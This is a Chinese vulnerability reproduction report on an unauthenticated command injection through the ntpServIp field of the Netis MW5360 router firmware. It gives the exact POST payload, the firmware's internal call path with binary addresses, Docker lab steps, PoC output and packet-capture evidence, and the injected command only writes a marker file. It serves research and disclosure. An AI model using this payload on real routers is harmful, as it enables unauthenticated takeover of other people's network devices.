# VULN-mw5360-34-cmdinj-ntpservip —— Netis MW5360 V1.0.1.7563 未授权 ntpServIp 命令注入（cscripts time.sh）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`time.sh` 分支 `call_time`（0x412ea0）把 MIB 的 `ntpServIp`（oid 0x171）不加引号
  地拼进 `RunSystemCmd("ntp -s -z %d -i 5 -h %s &", atoi(ntpTimeZone), ntpServIp)`（0x4130f0）。
  `RunSystemCmd` 最后把格式化后的整条字符串交给 `/bin/sh`，一个 `;` 即可断句并执行后续命令
  —— **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `time_set=1&ntpEnabled=1&ntpServIp=x;echo${IFS}RV-e2f8fbcb717f4c8548a8eafa>/tmp/r34;#`。`skk_set` → loop_set 写入 MIB；同一张 setter
  表的 `time_set` 表项（第 53 项）随后调 `time_call`（0x41493c）→
  `RunSystemCmd("/bin/script/time.sh")`（0x414970，skk_set.c 行 0x356）。全程不带 Cookie，
  `skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` 返回 `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-34-cmdinj-ntpservip.pcap` —— 82 帧，46892 字节，sha256
    `ddb4c39137e4ae22cbbb0d734eac2c5ddfc66d45b0a38bcf77e6fbefede93b27`，
    本次运行 nonce `RV-e2f8fbcb717f4c8548a8eafa`（PCAP 原始字节中出现 6 次）
  - `poc/vuln-mw5360-34-cmdinj-ntpservip.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11（同一
  `skk_set` 入口）一致。
- **无需非默认配置**：容器出厂状态即可触发（`ntpEnabled` 默认就是 1）。
- **字段**：`ntpServIp` 是 128 字节字符串（mib_table：oid 0x171，type 2，pMib+0x11f8，
  size 128）。payload 50 字符，不截断：
  `x;echo${IFS}RV-e2f8fbcb717f4c8548a8eafa>/tmp/r34;#`
  （`${IFS}` 提供空格）。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `time.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`，netis.cgi 的 `RunSystemCmd("/bin/script/time.sh")` 在本 lab 里以
  exec-format 错误失败（输出见 §5.2）。PoC 因此用

      docker exec mw5360_cscr_4 /hostbin/busybox timeout 15 \
          /qemu-mipsel-static /bin/script/time.sh

  直接跑同一个 vendor 脚本（就是 time_call 0x41493c 要跑的那个）。真实设备上这一步由
  netis.cgi 自己在该 skk_set 请求里经 `system()` 完成，不需要任何容器操作。
- **同函数另有第二个 sink（未单列条目）**：`call_time` 在 0x412f88 还有
  `RunSystemCmd("echo \"UTC%s\" >/etc/TZ", ntpTimeZone)`；但 `ntpTimeZone` 只有 8 字节
  （oid 0x170，type 0x10 base64，解码后 ≤7 字符）并且要含一个空格才走到该分支，注入能力有限
  （可实现引号内 `$(...)` 命令替换）。本条只申报 ntpServIp 这一条未加引号的完整注入。
- **与已有条目不同根因**：VULN-mw5360-01..04 是 netis.cgi 自己的 setter（tools_set 等）；
  本条在 `/bin/script/cscripts` 的 `time.sh`（call_time）里，sink 是
  `ntp -s -z %d -i 5 -h %s &`，字段 `ntpServIp`，与前者不同二进制、不同函数、不同字段。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_cscr_4 $IMG`，`docker port mw5360_cscr_4 80/tcp`
  → 宿主端口 56539；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用 `docker exec mw5360_cscr_4 /hostbin/busybox sh -c "cat /tmp/r34"`
  读容器内标记文件（lab 观测手段，不是漏洞的一部分）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_cscr_4 "$IMG"
PORT=$(docker port mw5360_cscr_4 80/tcp | sed 's/.*://')
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-34-cmdinj-ntpservip.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-34-cmdinj-ntpservip.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-34-cmdinj-ntpservip \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-34-cmdinj-ntpservip.pcap`，82 帧，46892 字节
- sha256：`ddb4c39137e4ae22cbbb0d734eac2c5ddfc66d45b0a38bcf77e6fbefede93b27`
- nonce：`RV-e2f8fbcb717f4c8548a8eafa`，PCAP 原始字节出现 6 次（4 个请求的 `X-Repro-Nonce`
  头 + frame 46 请求体里的 payload + frame 59 的 skk_get 响应回显）
- 请求/响应帧（`tshark -r ... -d tcp.port==56539,http -Y http`）：

```
frame  5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState  -> frame 23  200
frame 32  POST /cgi-bin/skk_set.cgi  body=time_set=1&ntpEnabled=1&ntpServIp=time.windows.com
                                                                             -> frame 37  200
frame 46  POST /cgi-bin/skk_set.cgi  body=time_set=1&ntpEnabled=1&ntpServIp=
             x%3Becho%24%7BIFS%7DRV-e2f8fbcb717f4c8548a8eafa%3E%2Ftmp%2Fr34%3B%23
                                                                             -> frame 51  200
frame 59  GET  /cgi-bin/skk_get.cgi                                          -> frame 79  200
```

- frame 46 的请求体解码后是 `time_set=1&ntpEnabled=1&ntpServIp=x;echo${IFS}RV-e2f8fbcb717f4c8548a8eafa>/tmp/r34;#`
- 4 个请求全部带 `X-Repro-Nonce: RV-e2f8fbcb717f4c8548a8eafa`；整段会话没有 `Cookie:` 头

### 5.2 PoC 输出（本次抓包 run，同 nonce）

```
[PASS] baseline: marker does not contain this run's nonce: marker=/tmp/r34 content=''
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign ntpServIp=time.windows.com -> SUCCESS, time.sh writes no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] control: payload stored in MIB but time.sh not run -> no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] ntpServIp in MIB equals the payload (skk_get): HTTP 200 payload_len=50
time.sh output tail（摘录，原文夹有 ELF 头字节）: /bin/ntp: line 6: syntax error: unterminated quoted string
[PASS] trigger: time.sh ran the injected command - marker contains the nonce: marker=/tmp/r34 content='RV-e2f8fbcb717f4c8548a8eafa'
REPRO_VERDICT: PASS ...
```

（上面 `time.sh` 输出里的 `/bin/ntp: ... not found` 是 lab 的 binfmt 限制：`ntp` 二进制
`e_ident[8]=1` 不能直接 exec，shell 把它当脚本读；注入的 `;` 让 shell 先跑 `echo` 再走到
`ntp`。）

### 5.3 关键响应 / 产物

- `skk_set.cgi` 三次响应 body 均为 `["SUCCESS"]`（frame 37 / 51 的响应）
- 触发后 `skk_get.cgi` 的 JSON 里 `"ntpServIp":"x;echo${IFS}RV-e2f8fbcb717f4c8548a8eafa>/tmp/r34;#"`
  —— 证明提交值确实写进 MIB 的 ntpServIp（oid 0x171），`call_time` 再 `apmib_get(0x171)`
  读回并送进 `RunSystemCmd`
- 触发后容器内 `/tmp/r34` 内容精确等于本次 nonce

### 5.4 静态依据

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表 0x43b290（8 字节表项 {name, fn}）：第 28 项 `time.sh` → 0x412ea0（`call_time`）
- `call_time`（0x412ea0）：
  - 0x412ef4 `RunSystemCmd("killall -9 ntp > /dev/null 2>&1")`（字符串 0x4263e0）
  - 0x412f08 `apmib_get(0x16f, $fp+0x24)` —— ntpEnabled（1 字节）
  - 0x412f1c `apmib_get(0x170, $fp+0x28)` —— ntpTimeZone（type 0x10 base64，8 字节）
  - 0x412f30 `apmib_get(0x171, $fp+0x30)` —— ntpServIp（128 字节字符串）
  - 0x412f44 `strchr(ntpTimeZone, 0x20)`；命中则把空格置 0，并在 0x412f88 调
    `RunSystemCmd("echo \"UTC%s\" >/etc/TZ", tz)`（行号 0x20）
  - 0x4130ac `ntpEnabled == 1` 分支 → 0x4130bc `atoi(tz)` → 0x4130f0
    `RunSystemCmd(0x426420 = "ntp -s -z %d -i 5 -h %s &", atoi(tz), ntpServIp)`，行号 0x34
  - 0x426400 `time.c`、0x42643c `call_time`（RunSystemCmd 的 file/func 参数）
- `/bin/netis.cgi.mips`（基址 0x400000）：
  - `skk_set` 0x419790 → 分派循环 0x4193b4 遍历 setter 表 0x43b2a0（20 字节表项
    {name, h1, h2, w3, w4}）；第 53 项 = {name 0x428268 "time_set", h1 0x4148f4,
    h2 0x41493c `time_call`, w3 0x4409d0}。请求里带 `time_set=1` 即命中该表项。
  - `loop_set` 0x41653c（子函数 0x41552c）按表单字段名查 libapmib 的 `mib_table` 写 MIB：
    `ntpServIp` → oid 0x171，type 2，pMib+0x11f8，size 128。
  - 写入成功后分派器调 h2（0x41961c..0x4196b4）→ `time_call` 0x41493c，在 0x414970 调
    `RunSystemCmd("/bin/script/time.sh")`（skk_set.c 行 0x356）。
  - `RunSystemCmd` = PLT 0x42a3a0（libapmib），内部 `vsnprintf` 后 `system()`；`%s` 没有任何
    引号/转义，`;` 直接断句。
- libapmib `mib_table`（0x49bcc 起，每条 0x44 字节）：0x16f ntpEnabled size 1；
  0x170 ntpTimeZone type 0x10 size 8；0x171 ntpServIp type 2 off 0x11f8 size 128。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/r34` | 不含本次 nonce | 空（文件不存在） |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | `time_set=1&ntpEnabled=1&ntpServIp=time.windows.com` → 跑 time.sh | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 对照 2 | 同一 POST 换成 payload，但不跑 time.sh | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 字段确认 | `GET skk_get.cgi` | `ntpServIp` 字段 == payload | 命中 |
| 触发 | 跑 time.sh（qemu 直接调用） | `/tmp/r34` == 本次 nonce | `RV-e2f8fbcb717f4c8548a8eafa` |

判定：同时满足「对照不落 nonce + 触发后 `/tmp/r34` 精确等于本次 nonce + PCAP 含本次 nonce」
→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上 `ntp`
  二进制的实际行为（`-h` 参数怎么用、是否要 DNS 解析）未测。
- **触发步骤在 lab 由 PoC 代跑 vendor 脚本**（binfmt 限制，见 §2）；真机上由 netis.cgi 的
  `time_call` 在同一请求内 `system("/bin/script/time.sh")` 完成。
- **未穷举 cscripts 其它 subcommand 的其它字段**（ddns/samba/qos 等见研判记录，本轮没有
  找到它们的未认证触发路径）。
- **同函数第二 sink**（ntpTimeZone → `echo "UTC%s" >/etc/TZ`，0x412f88）只做了静态确认，
  未在本条里做动态验证（字段仅 8 字节，注入能力有限）。
- **未测认证态**（带 session 的请求）以及 `skk_set` 表项 `ntp_set`（第 54 项，另一个走
  time_call 的表项）是否同样可达。
- **未测 MIB 持久化**（apmib 保存到 flash）对重启后行为的影响。

## 8. 参考

- 静态工具：`agents/cscr/cs_dis.py`、`cxref.py`、`dumprange.py`（capstone，cscripts / netis.cgi）
- 同固件其他交付：`REPORT-VULN-mw5360-27-cmdinj-quickset-domainname.md`（同 skk_set 家族的
  命令注入）、`REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 skk_set 未授权入口）、
  `REPORT-VULN-mw5360-35-cmdinj-password-chpasswd.md`、`REPORT-VULN-mw5360-36-cmdinj-devicename-hostname.md`
  （本轮另两条 cscripts 注入）
